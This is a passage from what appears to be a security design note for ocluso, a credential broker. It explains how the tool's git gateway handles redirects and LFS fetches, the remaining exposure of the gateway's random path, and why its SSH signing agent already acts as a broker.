  and connected to by any program of any user on the machine; unlike the HTTP gateway, which wants
  the stand-in, git sends nothing that could tell the caller from a stranger. The path does that.

A redirect to the same host (a renamed repository) is rewritten to stay on the gateway; git would
otherwise follow it to the real host, where it has no credential. A redirect elsewhere is passed
on, and git follows it without the token. LFS objects that a host serves from an address of its
own choosing are fetched by git-lfs directly, not through the gateway.

The caveat that remains: the random path is in git's command line while it runs, where a process
running as you can read it (as it can read the stand-in). It lasts as long as the session and
leads only to the pinned host's git endpoints. A unix-socket transport would close that; git
cannot speak one as an HTTP remote.

**ssh-sign** is already a broker. ocluso's SSH agent (`internal/cli/sshagent.go`) signs on a unix
socket, never releases the private key, authenticates the peer with `agent.Peer()`, detects agents
with `agent.Of()`, and offers keys per policy — the broker guarantee, already shipped. Phase 2's
UID split applies to it unchanged: run that agent as `_ocluso` (a launchd/user change, not a
rewrite) and its keys move off your UID like the HTTP/git keychain. There is deliberately no code
change here — relocating a mature, tested signing path blind would be a regression risk for no
security gain. For production logins, `--no-agents` and `--touch-id` remain the per-key controls.
